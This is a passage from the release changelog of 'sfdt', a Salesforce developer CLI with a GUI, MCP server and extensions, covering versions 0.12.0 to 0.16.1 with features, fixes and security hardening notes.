- **Bundled skills audited and refreshed** (see `docs/skills-audit-2026-07-12.md`): the `sfdt-cli` skill now documents all 42 commands (was ~18) including `deploy --smart` and the multi-provider AI system; fixed wrong CLI syntax in `sf-data` (`sf data import bulk`), `sf-pmd-scan` (Code Analyzer v5 `--config-file`/`--target`), and `sf-flow-review` (scanner flags, contradictory `$Label` guidance); removed project-specific leftovers; descriptions made more assertive about trigger contexts; every skill now declares `license: Apache-2.0`.

## [0.16.1] - 2026-07-09

### Security

- **flow-core source parsers are now linear-time.** The dependency source-parser regexes were rewritten to avoid catastrophic backtracking flagged by CodeQL (ReDoS), so `sfdt dependencies --gaps` and the inferred-edge overlay can't be stalled by adversarial source input. Ships in `@sfdt/flow-core` 0.9.6.

### Changed

- **Relicensed from MIT to Apache-2.0.** All packages (`@sfdt/cli`, `@sfdt/flow-core`, `@sfdt/plugin`, `sfdt-devtools`) now carry the Apache-2.0 license for its explicit patent grant and defensive-termination clause.
- Bumped `@sfdt/flow-core` to 0.9.6 (linear-time source-parser regexes; see Security).

### Fixed

- **CI publish reliability.** Pinned `npm@11.18.0` for OIDC trusted publishing (fixes `ENEEDAUTH`) and made the publish gate self-healing so a version already bumped but not yet on npm still publishes on the next run.

### Dependencies

- Bumped `@types/node` to 25.9.4 (dev).

## [0.16.0] - 2026-07-09

### Added

- **Dependency graph — seed + expand-on-click.** The GUI Dependency Graph is now a seed-and-expand explorer: pick a component by name + type and click nodes to expand their neighbours in both directions (capped, with "has more" badges) via new `/api/dependencies/resolve` (name+type → Id) and `/api/dependencies/neighbors` (Id → neighbours) routes, instead of loading a whole bulk graph. Node positions are preserved across expansion, and the resolvable type set is driven by a single shared `METADATA_TYPE_REGISTRY` in `@sfdt/flow-core` so the CLI and graph stay in lockstep.
- **Source-parsed dependency gap report.** `sfdt dependencies <name> --gaps` finds inferred edges the Tooling API misses — dynamic Apex, LWC `@salesforce/apex`, formula references, Flow references — by parsing source offline (`--org` additionally diffs against the org to mark each edge MISSING vs confirmed). Also surfaced by `GET /api/dependencies/gaps` and a new GUI "Gaps" panel.
- **Inferred-edge overlay on the dependency graph.** A client-only "Show inferred" toggle overlays the source-parsed gaps as dashed edges, reconciled onto existing nodes or shown as synthetic `inferred:<type>:<name>` nodes.
- **MCP tool-use examples.** Every multi-parameter MCP tool (22 tools with 2+ inputSchema properties or an enum/array param) now carries realistic example invocations to improve agent tool selection; an invariant test asserts each in-scope tool's examples are present and schema-valid.
- **Registry-driven dependency chips + result cap.** The GUI dependency view renders registry-driven type chips (Apex/Trigger/VF page+component/Flow/LWC/Aura, with CustomObject/CustomField opt-in); `/api/dependencies` now applies `LIMIT 5000` and returns a `truncated` flag (with a banner) when results exceed the cap.
- **GUI: Agent Test + Retrofit pages.** The dashboard gains an **Agent Test** page (run an Agentforce agent test by spec/org, streamed live) and a **Retrofit** page (retrieve a metadata set from a source org and validate-only or `--execute` deploy to a target). Both stream over the existing `/api/command/run` SSE runner; `agent-test` and `retrofit` are added to the native-CLI allowlist with strict arg validation (`--execute` is audit-logged as a mutating op).

- **MCP mutating + test tools.** The MCP server gains the previously-owed mutating tools — `sfdt_release`, `sfdt_scratch_create`/`sfdt_scratch_delete`/`sfdt_scratch_pool`, `sfdt_data_import`/`sfdt_data_delete` (all `confirmExecution`-gated) — plus read-only `sfdt_data_export` and a `sfdt_test` runner (with optional `classNames`). Combined with `sfdt_history`, the MCP surface now covers the full CLI lifecycle for agentic workflows.

- **Run history** — sfdt now keeps a durable, queryable history of runs instead of only the latest snapshot. A compact SQLite index (`logs/history.db`, via the `node:sqlite` already used by the pull cache) records every audit/monitor/quality/test/deploy/rollback/agent-test run (type, timestamp, org, exit code, duration, a small summary), and `audit`/`monitor` now also archive full timestamped snapshots under `logs/audit-results/` / `logs/monitor-results/` (like preflight/quality/drift/test already did). New **`sfdt history`** command (`--type`, `--limit`, `--json`) and MCP **`sfdt_history`** tool surface it, so org-health/coverage/deploy outcomes can be trended over time. Recording is best-effort — a history failure never fails the command.

- **`sfdt test --class-names <list>`** — run only a specific comma-separated set of Apex test classes, overriding the configured `testConfig.testClasses` for that run (the runner already batches whatever list it's given). Powers the VS Code "▶ Run test class" CodeLens and targeted CI runs.

- **Native messaging host now serves the read-only kinds.** The Chrome extension's fallback transport (`@sfdt/host`, used when the `sfdt ui` HTTP bridge isn't running) previously answered only `ping`/`version` and returned `NOT_IMPLEMENTED` for everything else. It now handles the read-only kinds — `quality` (in-process via `@sfdt/flow-core`, no org/project needed), plus `scan`/`compare`/`drift`/`org-health` (which spawn the `sfdt` CLI or read `logs/*-latest.json`, reshaped to match the HTTP bridge's response contract). Mutating kinds (`deploy`/`rollback`/`ai`) stay bridge-only. Because Chrome launches the host outside any project, `sfdt extension install-host` now records the project root in a host config file (`~/.config/sfdt-host.json`); a new `--project-root <path>` flag overrides the auto-detected project, and the host also honours `SFDT_PROJECT_ROOT`.

- **`sfdt skills export --target pack`** — emit an [`npx skills add`](https://github.com/vercel-labs/skills)-compatible skills pack (a root `manifest.json` plus a copy of every skill folder) so coding agents can install SFDT's Salesforce workflows the same way as `forcedotcom/sf-skills`. The manifest mirrors the vercel-labs/skills schema (`version`, `skills[]` with `name`/`path`/`folderPath`/`category`/`files`/`description`); output directory is `--out` (default `./sfdt-skills-pack`). The existing IDE-rules targets (`claude`/`cursor`/`codex`/`windsurf`) are unchanged. The package now ships `skills/`, so the export works from a global install.

- **`sfdt agent-test`** — run an Agentforce agent test (`sf agent test run`, an `AiEvaluationDefinition`) as a CI gate. Pass/fail comes from the CLI exit code; `--notify` dispatches an `agent-test-success`/`agent-test-failure` notification and `--pr-comment` decorates the current PR. Flags: `--spec` (required), `--org`, `--wait`. (A numeric pass-rate threshold is a planned follow-up pending confirmation of the agent-test JSON schema.)

- **Agentforce metadata in smart-deploy deltas and manifests.** The metadata mapper (and its shell mirror) now recognise Agentforce / Einstein agent types — `Bot`, `BotVersion` (member `Bot.Version`), `GenAiPlanner`, `GenAiPlannerBundle`, `GenAiPlugin`, `GenAiFunction`, `GenAiPromptTemplate`, `AiEvaluationDefinition`, and `AiAuthoringBundle` (the Agent Script authoring bundle, folder-detected since its `.bundle-meta.xml`/`.agent` files have no distinctive suffix). Previously these changes mapped to UNKNOWN and were silently dropped from `deploy --smart` deltas and `sfdt manifest` output. Suffixes/directories verified against the Salesforce metadata registry.

- **Four new read-only MCP tools** — `sfdt_coverage` (Apex coverage), `sfdt_scan` (org metadata inventory), `sfdt_dependencies` (component references), and `sfdt_flow_scan` (Flow quality analysis), each wrapping the existing `--json` CLI command. Brings the MCP surface to 21 tools.

- **Salesforce Code Analyzer v5 in `sfdt quality`.** The static scan now runs `sf code-analyzer run` (the v5 just-in-time plugin — PMD 7, ESLint, RetireJS) instead of the retired v4 `sf scanner run`, falling back to v4 only if that's the only plugin present and otherwise reporting the scan as SKIPPED (never a fabricated clean result). New `--include-fixes` requests actionable fixes/suggestions (`--include-fixes --include-suggestions`), enriching the output that `--fix-plan` feeds to the AI. The result parser handles the v5 flat `violations[]`/`locations[]` shape in addition to v4 and the skip marker.

- **`sfdt test --logic`** — run Apex and Flow tests together in one pass via Salesforce's Spring '26 `sf logic run test` (Flow tests named `FlowTesting.<name>`; requires the org "View All Data" permission). Flags: `--org`, `--test-level`, `--tests`, `--category Apex|Flow`, `--code-coverage`, `--wait` (default 30 min; the underlying command is async and sfdt waits for results). Arg building lives in the pure, unit-tested `src/lib/logic-test.js`. On failure (with `features.ai`) sfdt offers AI failure analysis for logic runs too — the shared analyzer feeds it the captured run output (logic results aren't written to the standard result dir), and every provider gets the context injected.

- **Cross-org release-version warning.** `sfdt compare` and `sfdt retrofit` now detect when the two orgs run different Salesforce releases (best-effort via each org's REST version list) and print a heads-up before comparing/deploying — metadata valid on one release may not deploy cleanly to another. Non-fatal and skipped for org↔local comparisons or when a release can't be determined; `retrofit --json` reports it as `releaseMismatch`. The release-detection helper (`expectedGaApiVersion`/`detectOrgRelease`, previously private to the monitor runner) moved to a shared `src/lib/org-release.js`.

- **`sfdt quality --api67`** — API v67 (Summer '26 user-mode-by-default) readiness scan of local Apex: flags `WITH SECURITY_ENFORCED` (no longer compiles at v67), classes with no sharing declaration, and `without sharing` classes doing DML/SOQL; `--json` emits the sf envelope; exit code 1 only when blocking errors exist and `sourceApiVersion` ≥ 67. Comment/string-sanitized scanning avoids false positives.
- **`sfdt quality --test-hints`** — advisory check flagging `@IsTest` classes that carry no `@IsTest(testFor=...)` annotation (invisible to Spring '26 RunRelevantTests selection and to smart deploy's annotation-aware widening).
- **Annotation-aware smart-deploy test selection.** When smart deploy picks `RunSpecifiedTests`, it now also includes test classes whose `@IsTest(testFor='Type:Name')` targets a changed component and every `@IsTest(critical=true)` class, merged with the existing name-heuristic selection.
- **New org-health checks.** `audit mfa-readiness` (users without phishing-resistant MFA — security key, WebAuthn, or built-in authenticator — ahead of the July 2026 enforcement), `audit soap-logins` (SOAP `login()` traffic on API versions 31–64, retiring Summer '27, configurable `audit.soapLoginLookbackDays`); the connected-apps check now notes the External Client Apps migration; `monitor limits` reports the Summer '26 elastic async Apex entries when present and warns in the overflow band; `monitor org-info` reports the org's release version and preview status. All degrade to warn when the org can't run them.
- **GUI: run from the dashboard.** Audit and Monitor pages gained "Run now" (SSE-streamed); Scratch, Data, and Docs pages gained real create/delete/pool-fill, export/import/delete, and generate actions — mutating actions behind in-app confirmation dialogs that also work inside the VS Code-embedded dashboard (no `window.confirm`).

- **`sfdt deploy --tag / --create-pr / --notify`.** The post-deploy automations the deployment script always supported (git tag, PR creation via `gh`, success/failure notifications) were only reachable from the GUI Release Hub; they are now first-class CLI flags. `--tag` pre-selects "tag after deployment" in interactive runs and tags automatically in CI; `--create-pr` and `--notify` work in both modes (the non-interactive path now also sends the deploy-success event, which it previously never did). Flags apply to the standard manifest deploy only — combining them with `--smart`, `--managed`, or `--source-dir` warns instead of silently doing nothing.
- **Google Chat notification channel.** `notifications.channels[]` accepts `type: "googlechat"` (incoming-webhook based, secret referenced by env-var name via `webhookUrlEnv`), with the same `events` filter and `severityThreshold` semantics as Slack/Teams.
- **`docs.*` config keys now drive `sfdt docs generate`.** `docs.roleGuides` (with `docs.roles`) enables AI role guides without the `--roles` flag (gated on `features.ai`); AI overviews default on when `features.ai && docs.ai !== false` with new `--no-ai` to force off (`--ai` still forces on); `docs.diagrams` emits the ER-diagram page (`diagrams/erd.md`, linked in the MkDocs nav) during `generate`, with `--no-diagrams` to opt out.
- **Config-driven smoke tests and script tunables.** `smokeTests.testClasses` now reaches `sfdt smoke` (via `SFDT_SMOKE_TESTS`), and `defaultBranch` / `testConfig.parallelDelay` are flattened to `SFDT_DEFAULT_BRANCH` / `SFDT_PARALLEL_DELAY`. For all three, a user-exported env var wins over config.

### Fixed

- **Org-health MFA check no longer fails CI on orgs without `TwoFactorMethodsInfo`.** The `audit` "MFA coverage" check threw a hard error (non-zero exit) when the org couldn't query `TwoFactorMethodsInfo` (e.g. Dev Hub / Developer Edition), while its sibling "MFA enforcement readiness" correctly degraded to a warning. Both now degrade to warn, honouring the "a missing/permission-gated API must not fail `audit all`" rule.
- **Preflight dependency check no longer 500s when `MetadataComponentDependency` is unavailable.** `GET /api/dependencies/preflight` returned HTTP 500 (surfaced in the GUI as a raw error dump with the full SOQL/stack) when the Tooling `MetadataComponentDependency` object wasn't queryable in the org. It now degrades to a clean "dependency data unavailable in this org" warning, matching the audit/monitor runners.
- **`sfdt smoke` could never load configured smoke tests** — the script read a config filename that doesn't exist (`.sfdt/sfdt.config.json` instead of `.sfdt/config.json`), so configured test classes were silently ignored and CI runs skipped smoke tests entirely.
- **A missing code scanner no longer reads as a passing quality scan.** `code-analyzer.sh` labels its fallback result `status: "skipped"` with a reason, `sfdt quality` prints an explicit warning with install instructions, and the GUI/snapshot parser reports `SKIPPED` (with the real reason — a crashed scanner is no longer mislabelled "not installed") instead of a clean `PASS`.
- **CI monitor template no longer suggests scraping the auth URL from `sf org display`** — since sf CLI 2.136.8 that output is redacted; the template now points at `sf org auth show-sfdx-auth-url`. (A repo-wide sweep confirmed no sfdt code parses redacted fields.)

### Changed

- **Bumped `@sfdt/flow-core` to 0.9.5** — the shared dependency-analysis core gains the single `METADATA_TYPE_REGISTRY` (driving CLI + graph source types), `neighborsQuery` for graph expand-on-click, and the source-parsing extractors for inferred dependency edges. Stays within the `^0.9.0` range consumed by `@sfdt/cli` and `@sfdt/extension`, so no dependency-range change is required.
- **`sfdt deploy` now detects any `.xml` manifest in the manifest directory, not just the generated `rl-*-package.xml` convention.** The interactive picker and the non-interactive auto-select both offer plain `package.xml` files, `sf project generate manifest` output, and un-named `sfdt manifest` previews (`preview-package.xml`). Versioned `rl-*` manifests are still listed first (and still preferred by auto-select); companion `*-destructiveChanges.xml` and `*no-overwrite*.xml` files are excluded, as are the `deploy/` and `deployed/` subfolders. The "no manifests found" error now says what was searched and how to generate one.



## [0.15.2] - 2026-07-02

### Added

- **`RunRelevantTests` support (Salesforce Spring '26 beta, API 66+).** The new Salesforce test level — the org analyzes the deployment payload and runs only the tests relevant to it — is now selectable everywhere a test level can be chosen manually: the GUI Release Hub deploy step, the interactive deployment assistant menu, and the MCP `sfdt_validate`/`sfdt_deploy` tools. Smart deploy can opt in via `deployment.smart.useRelevantTests` (default `false`): on a non-production org with `sourceApiVersion` ≥ 66 it replaces the `RunLocalTests` fallback; production deploys are never auto-downgraded and stay pinned to `RunLocalTests`. Caveat: the feature is beta and a known sf CLI issue ([forcedotcom/cli#3565](https://github.com/forcedotcom/cli/issues/3565)) can cause `deploy validate` to run zero tests with this level — verify with `--json` output.

### Changed

- **Bumped `@sfdt/flow-core` to 0.9.4** — record-triggered flow **event** detection now reads `recordTriggerType` (the `triggerType` field holds the *timing* — before/after save — not the event). Previously every save-triggered flow's event normalised to "Unknown", collapsing distinct Create-only and Update-only flows into a single conflict bucket, so `audit`/Flow Intelligence reported trigger conflicts that don't exist. Affects every flow-core consumer (CLI, GUI, Chrome extension, VS Code extension).

### Fixed

- **The VS Code dashboard webview can embed the GUI again.** The GUI server now sends `Content-Security-Policy: frame-ancestors 'self' vscode-webview:` instead of `X-Frame-Options: SAMEORIGIN`, which blocked the cross-origin `vscode-webview://` frame and left the dashboard panel blank. Framing by arbitrary web origins remains blocked, and the server still binds to localhost only.

## [0.15.1] - 2026-07-01

### Changed

- **Preflight safety flags are now editable from the GUI Settings page.** `deployment.preflight.*` was previously API-locked (read-only in the dashboard, 403 on write); it's now writable via `PATCH /api/config` with an inline safety caution instead of a hard lock. `defaultOrg`, `plugins`, and `mcp.salesforce.*` remain locked.

### Fixed

- **Deploy picker & Release Hub no longer list `manifest/release/deploy/` and `deployed/` artifacts.** Under `manifestLayout: "subpath"`, the manifest scan swept every `rl-*-package.xml` one level deep into the picker, ballooning it past the expected choices; because the CLI captured results in an unquoted array, a project path containing a space also word-split the list and broke `select`. Both the CLI (`deployment-assistant.sh`) and the GUI (`/api/manifests`) now exclude the `deploy/` and `deployed/` subfolders, and the CLI reads results newline-delimited. Rollbacks are unaffected (the post-deploy flow and Rollback step read `deployed/` on their own).

## [0.15.0] - 2026-06-29

A large feature release completing the sfdx-hardis parity effort: a multi-channel notifier, smart delta deployments with an optional coding-agent auto-fix loop, CI/CD pipeline templates, PR decoration and cross-org retrofit, two new analysis commands, and a brand-new Salesforce CLI plugin — all sharing one org-health rulebook in `@sfdt/flow-core`.

### Added

- **`sfdt notify` — multi-channel notifications.** A provider-agnostic dispatcher for Slack, MS Teams, generic webhook, Grafana Loki, and email (lazy-loaded nodemailer). Channels are configured under a new `notifications` block with per-channel event filters and a severity threshold; channel secrets are referenced by env-var **name**, never inline. `sfdt notify <event>` and `notify snapshot --type audit|monitor` drive it, and `audit all` / `monitor all` accept `--notify` to push a snapshot after a run. When `notifications.summary.enabled`, an AI **executive-summary** digest (editable `monitor-summary` prompt, snapshot redacted, works for every provider) becomes the message body.
- **`sfdt deploy --smart` — smart delta deploy.** Computes a git delta (reusing the `manifest` engine), applies `package-no-overwrite.xml` protection, picks the minimal safe test level (`NoTestRun` / `RunSpecifiedTests` / `RunLocalTests`, never downgraded in production), and runs a self-contained non-interactive `sf project deploy validate|start` with no archive/commit side effects. `--ai-fix` analyses failures via the editable `deploy-error` prompt; with `ai.agent.enabled` + `ai.agent.allowWrite` (CLI providers only) a **bounded, default-off coding-agent auto-fix loop** edits the repo and re-validates via dry-run each turn (never deploys).
- **`sfdt ci init` — CI/CD pipeline templates.** Generates a ready-to-use scheduled-monitor or PR-deploy pipeline for GitHub, GitLab, Azure, or Bitbucket (`--provider`/`--type`). `sfdt monitor schedule` is a thin alias.
- **`sfdt dependencies <name> --type` and `sfdt coverage`.** `dependencies` answers "what references this / what does this reference" via `MetadataComponentDependency`; `coverage` reports org-wide + per-class Apex coverage with a non-zero-exit CI gate (`--threshold`). Both emit the sf-native JSON envelope.
- **`sfdt pr comment` and `sfdt retrofit`.** `pr comment --type audit|monitor` (or `--body`/`--file`) posts the latest snapshot to the current PR via a thin `gh` wrapper, and `deploy --smart --pr-comment` decorates the PR with the delta + outcome. `retrofit --source <a> --target <b>` retrieves a configurable metadata set from a source org, commits, then smart-deploys to the target (validate-only unless `--execute`).
- **`@sfdt/plugin` — Salesforce CLI plugin.** A new thin oclif wrapper that exposes the whole CLI as `sf sfdt <command>` (`sf plugins install @sfdt/plugin`). It reimplements no logic — commands forward argv to the bundled `sfdt` binary and stream output (including `--json`) verbatim. Published coupled to the CLI.
- **Expanded org-health checks.** `audit` grows to ~15 checks (inactive flows/validation rules/workflow rules, unused permission sets, connected apps, missing field descriptions, unreferenced Apex, object- and field-level access lint) and `monitor` to ~7 (org info, deploy history, deprecated API, flow errors). Beta/license-gated checks degrade to `warn` (never `error`) when the org can't run them, so `audit all` / `monitor all` don't fail CI over a missing API.
- **New config blocks** — `notifications`, `ai.agent`, and `deployment.smart` (template + schema + validation).
- **New MCP tools** — `sfdt_notify`, `sfdt_pr_comment`, and `sfdt_retrofit`; `sfdt_deploy` extended with `smart`/`deltaBase`/`deltaHead`/`dryRun`.
- **GUI** — a Notifications page (redacted channel descriptors + test action) plus Scratch, Data, and Docs pages and an org-wide coverage section, backed by new read-only `/api/{notifications,scratch,data,docs,coverage}` routes.
- **`--agent` non-interactive mode** on `explain`, `review`, and `quality`, so coding agents can drive these without blocking, plus per-metadata-type doc prompts (`doc-apex`/`doc-flow`/`doc-lwc`/`doc-object`).

### Changed

- **Org-health is now computed from one source of truth.** The CLI audit/monitor runners and the GUI import thresholds, severity bands, and summarisers from the shared `@sfdt/flow-core` rulebook instead of diverging copies; the CLI's license/limit warn thresholds unify to 0.75 (amber ≥75%, red ≥90%). **Bumped `@sfdt/flow-core` to 0.9.3** — adds the browser-safe `org-health-checks`, `coverage`, and `dependencies` modules that the new commands rely on, and lifts the flow-quality rulebook into flow-core (the CLI re-exports it, unchanged).
- **HTTP bridge implements every request kind.** The previously-stubbed `ai`, `drift`, `scan`, and `compare` kinds now run against the CLI's org logic (scan/compare at full parity with the commands; drift returns the latest snapshot, with an opt-in live-refresh); `ai` runs the prompt through the configured provider in the read-only sandbox.
- **Dependencies** — Docker CI actions bumped to v7/v4 and several dev/prod dependencies updated (prettier, typescript-eslint, vite, wxt, oclif, @vitejs/plugin-react, ora).

### Fixed

- **Notifier** redacts the Grafana Loki webhook payload (the generic-webhook path already did).
- **Smart deploy** removes the temp manifest directory it created if a manifest write throws.
- **GUI** scrubs the launch token from the address bar/history after reading it (persisted to `sessionStorage`), always closes the `/api/pull` SSE stream, and recovers from auth-handshake failures (plus a Settings UX fix).

### Security

- Defense-in-depth from the security review: the localhost-only GUI launch token is scrubbed from the browser URL and history after the handshake. Notifier secrets are referenced by env-var name only, and AI / webhook / Loki payloads are run through `redactSensitiveData` before egress.

## [0.14.1] - 2026-06-26

### Fixed

- **`sfdt audit` (and any command that validates config) no longer rejects a valid `mcp.parking` block.** The config template (`src/templates/sfdt.config.json`) ships an `mcp.parking` block and `src/lib/mcp-parking.js` reads it, but the validation schema (`src/lib/config-schema.json`) never listed `parking` under the `mcp` object — which is strict (`additionalProperties: false`). Any config generated by `sfdt init` therefore failed with `Invalid configuration: "mcp" contains unknown key "parking"`. The schema now allows the `parking` sub-keys (`enabled`, `thresholdBytes`, `ttlSeconds`, `cacheScope`); unknown keys under it are still rejected.

## [0.14.0] - 2026-06-25

### Added

- **Generic `http` AI provider** — a fourth `ai.provider` value, `http`, talks to any OpenAI-compatible `/chat/completions` endpoint (Ollama, OpenRouter, MiniMax, or any gateway) using Node's built-in `fetch` — no extra CLI to install. Configured via `ai.baseURL`, `ai.model`, `ai.apiKeyEnv` (the **name** of the env var holding the key; the key is never stored in config), plus optional `ai.headers` and `ai.timeoutMs`. Both single-shot (`runAiPrompt`) and streaming (the GUI chat) paths are supported. `sfdt init` now offers HTTP as a provider with follow-up prompts for the endpoint, model, and key env var.
- **HTTP-provider context shims** — because an HTTP model can't run tools, agentic commands (`changelog generate`, `release` notes, `test` failure analysis) and the GUI's changelog/release-notes endpoints now pre-gather the context they need (git history, test results) via new `src/lib/ai-context.js` helpers (`gatherGitLog`, `gatherLatestTestResults`, `frameProvidedContext`), gated on `providerSupportsAgenticTools(config)`. For release notes, the CLI writes the output file itself when the model can't.
- **Install methods** — an `install.sh` bootstrap (prerequisite checks + `npm install -g`), a Homebrew formula (`brew install scoobydrew83/sfdt/sfdt`), and CI publishing of the official multi-arch Docker image to GHCR (`ghcr.io/scoobydrew83/sfdt`) on each released version bump.

### Security

- With the `http` provider, prompt content (diffs, git logs) is transmitted to the configured endpoint; `redactSensitiveData` is applied to every outbound payload. CLI providers are unaffected — their read-only tool sandbox is unchanged.

## [0.13.1] - 2026-06-25

A small follow-up to 0.13.0 hardening the new org-health/data commands' error reporting, from the post-release code review.

### Fixed

- **`sfdt data delete` no longer reports incomplete deletes as clean.** A query whose `FROM` clause can't be parsed is recorded as `skipped` (rather than silently discarded), and a per-sObject delete that fails is surfaced too: `--json` now reports `status: "partial"` with top-level `skippedCount` and `errorCount`, and non-JSON mode warns for both. Automation checking `status === "success"` is no longer misled into treating a partial or failed delete as a clean one.
- **`sfdt audit`, `sfdt monitor`, `sfdt data` (export/import/delete), and the org-query helpers surface Salesforce CLI's real error message.** When an org is unreachable or a permission is missing, these now extract `sf`'s structured error text (from `stdout` or `stderr`) instead of the opaque `Command failed with exit code 1…` execa string, so failures read clearly.

### Changed

- **Internal:** deduplicated `query()` / `rawQuery()` into a shared `_execQuery` core and reused the shared `safeParse`, so error-handling fixes reach both paths automatically (no behavior change).
- **Docs:** corrected the `@sfdt/extension` privacy policy and README to match the shipped manifest (notably disclosing the `cookies` permission) and synced the store listing to v0.3.2 / 29 features. (Documentation only — the extension itself is unchanged at 0.3.2.)

## [0.13.0] - 2026-06-23

Adds a native **org health & operations** suite — clean-room reimplementations of org diagnose/audit, monitoring/backup, documentation generation, data-set management, and scratch-org pooling — surfaced across four consumers: the CLI, the web dashboard, the built-in MCP server, and a brand-new VS Code extension. No AGPL dependency.

### Added

- **`sfdt audit` command** — native org diagnostics inspired by sfdx-hardis with no AGPL dependency. Checks an audit trail, license usage, MFA coverage, unused Apex, inactive users, and deprecated API versions, returning normalised `{ id, title, status, summary, findings }` results and writing a `logs/audit-latest.json` snapshot. Supports `sfdt audit [check|all] --org --json`.
- **`sfdt monitor` command** — org monitoring and backup: org limits, Apex job failures, the Security Health Check score, and a full metadata backup (`sfdt monitor [check|all|backup] --org --json --backup`). Writes a `logs/monitor-latest.json` snapshot. Check-threshold defaults are centralised in `AUDIT_DEFAULTS`/`MONITOR_DEFAULTS` so they can't drift from the config template.
- **`sfdt docs` command** — native documentation generation: `sfdt docs generate` collects local metadata (custom objects + fields, Apex classes, Flows) into MkDocs-compatible markdown, and `sfdt docs diagram` builds a Mermaid ER diagram. An optional AI project overview is generated when an AI provider is configured (heuristic fallback otherwise).
- **`sfdt data` command** — data-set management over native `sf data export/import tree` plus bulk delete: `sfdt data list|export|import|delete <set>`.
- **`sfdt scratch` command** — scratch-org lifecycle and pooling: `sfdt scratch create|delete|list|pool [status|fill]`, with a pool tracked in `.sfdt/scratch-pool.json`.
- **VS Code extension (`@sfdt/vscode`)** — a thin UI over the CLI: an Org Health tree view that reads the audit/monitor snapshots (click to re-run a check), a command palette (“SFDT: Run Command…”) with dedicated deploy/preflight/audit/monitor/backup/docs commands, an embedded dashboard webview that spawns `sfdt ui`, and a status-bar item showing the active org and worst audit/monitor status.
- **GUI Org Audit & Org Monitor pages** — read-only `/api/audit` and `/api/monitor` routes serve the snapshots, rendered by a shared `HealthChecks` component (also embedded by the VS Code dashboard webview).
- **New MCP tools** — `sfdt_audit`, `sfdt_monitor`, and `sfdt_docs` expose the org diagnose/audit, monitoring/backup, and documentation commands to AI agents over the stdio MCP server.
- **Bridge `org-health` request kind** — the Chrome extension gains an Org Health panel backed by a typed `org-health` bridge RPC; the bridge protocol version moves `1.1 → 1.2` (additive).
- **Config blocks** — `audit`, `monitoring`, `docs`, `data`, and `scratch` blocks (plus matching feature flags) added to the config template and schema as the canonical user-editable source for the new commands.

### Changed

- **Centralised `describeFinding` in `@sfdt/flow-core`** — the org-health finding renderer had drifted into four near-identical copies (CLI audit, CLI monitor, GUI, extension) that disagreed on field handling. A single `health-findings.ts` (the union of all shapes — apiVersion / user / audit-trail / apex-job / license / limit / health-score / backup-error) now lives in flow-core and is imported by every surface, ending the per-surface drift that caused a license-rendering bug. This is why **`@sfdt/flow-core` is bumped to 0.9.2** (new additive exports) and republished alongside the CLI.
- **Renamed the legacy `sfut` namespace to `sfdt`** in the extension (#136).
- **CI builds `@sfdt/flow-core` before the GUI** — the GUI imports flow-core whose package `exports` resolve to compiled `dist/`, so `vite build` could not resolve it without a prior build.
- **`actions/checkout` bumped from v4 to v7** across the workflows.

### Fixed

- **`sfdt data delete` runs a delete for every query** instead of deduping by sObject, so a data set with multiple WHERE filters on the same object no longer leaves all-but-the-first query's records behind.
- **`sfdt audit`/`sfdt monitor` exit non-zero when any check has `error` status** (not only `fail`), so an unreachable org or a missing permission can't read as healthy in CI. Snapshots are now always persisted (even in `--json` mode) so the GUI and bridge never read stale data, and a snapshot-write failure warns on stderr instead of emitting a second JSON envelope to stdout.
- **`sfdt docs generate` AI overview now renders** — `runAiPrompt` resolves to `{ stdout, … }`, not a string, so the overview was always null.
- **SOQL datetime literals are valid** — milliseconds are stripped from `ISODate()` values (Salesforce rejects the `.000Z` that `toISOString()` emits), repairing the audit-trail, inactive-user, and Apex-job-failure WHERE clauses; `count()` now returns `totalSize` rather than `records.length` (always 0 for aggregate queries).
- **`org-query.rawQuery()` surfaces structured `sf` errors** (bad SOQL, missing sObject) instead of an opaque execa error, mirroring `query()`.
- **`checkUnusedApex` skips detection with a `warn` when no Apex coverage exists yet**, instead of flagging every class as unused.

### Security

- **`audit.minApiVersion` is coerced to a validated integer before interpolation into SOQL**, preventing SOQL injection from a crafted config value.
- **`sfdt data delete` and `sfdt scratch delete` now confirm before destructive actions** — interactive runs preview the org/queries/objects and prompt (defaulting to no); a `-y/--yes` flag skips it; non-interactive runs (`--json`, no TTY, or `SFDT_NON_INTERACTIVE`) refuse to delete unless `--yes` is passed. (`data delete` is not exposed over MCP, so no agent path is affected.)
- **Path-traversal hardening in test-log deletion** — `src/lib/gui-server/index.js` now requires `path.basename(filename) === filename` and that the resolved path stays within the `test-results` boundary, with tests covering backslash and URL-encoded bypasses.
- **Dependency bumps** — `semver` and `undici` (7.27.2 → 7.28.0) updated, plus routine development-dependency group updates (typescript-eslint, `@types/chrome`, happy-dom).

## [0.12.0] - 2026-06-15

Aligns the built-in MCP server with the 2026-07-28 RC of the Model Context Protocol, hardens the GUI's AI streaming path against prompt injection, and folds in a batch of CLI robustness work (shared git-ref/source-dir validation, earlier config diagnostics) plus dependency security overrides.

### Added

- **MCP 2026-07-28 RC alignment** — the parking envelope now uses SEP-2549 `ttlMs` + `cacheScope` (replacing the previous `expiresAt`), and a new optional config key `mcp.parking.cacheScope` (default `"session"`) controls cache scope. `tools/list` advertises `ttlMs`/`cacheScope` for the static catalog (24h, global), and `tools/call` reads and validates a W3C Trace Context from `params._meta`, includes `traceparent` in the stderr audit log, and echoes `_meta` on results.

### Changed

- **Tightened the `@modelcontextprotocol/sdk` pin** from `^1.29.0` to `~1.29.0` so an RC-aware SDK cannot land silently via `npm install`. The server relies on verified-but-undocumented SDK behaviors, so SDK bumps now require a deliberate, smoke-tested upgrade (a release-checklist gate was added for this).
- **MCP tool-call argument logging is now redacted to keys + byte size** (no values) in the stderr audit log.
- **Shared git-ref and source-dir handling** — new `git-utils` (`isSafeGitRef`, `resolveBaseRef`, `diffNameStatus`) and `source-dirs` (`buildSourceDirArgs`) libraries replace duplicated inline logic across `manifest`, `pr-description`, and the GUI server. As a result, `sfdt manifest` and `sfdt pr-description` now validate `--base`/`--head` refs before use.
- **`sfdt manifest --name` must start with an alphanumeric character**, matching the rule the GUI already enforced.
- **Config load now warns when `sfdx-project.json` `packageDirectories` paths don't exist on disk**, instead of failing later at deploy/manifest time.
- **`sfdt update` now prints an actionable error message** with a manual retry command when a self-update fails.
- **`org-inventory` distinguishes list failures from genuinely empty metadata types**, warning once with the aggregate instead of silently returning a partial inventory.

### Fixed

- **GUI log redaction now happens at ingest** — secret redaction was moved into the SSE `streamLines` path, so secrets no longer reach the in-memory log buffer or the browser's live log stream (previously only the persisted log was redacted, after the fact).
- **`sfdt pr-description` now scopes its diff to the merge-base.** It passed the raw `--base` ref to `git log`/`git diff`, so on a feature branch that had diverged from the base the description listed metadata changes that predated the branch. It now resolves the merge-base via `resolveBaseRef` first, matching `sfdt manifest`.

### Security

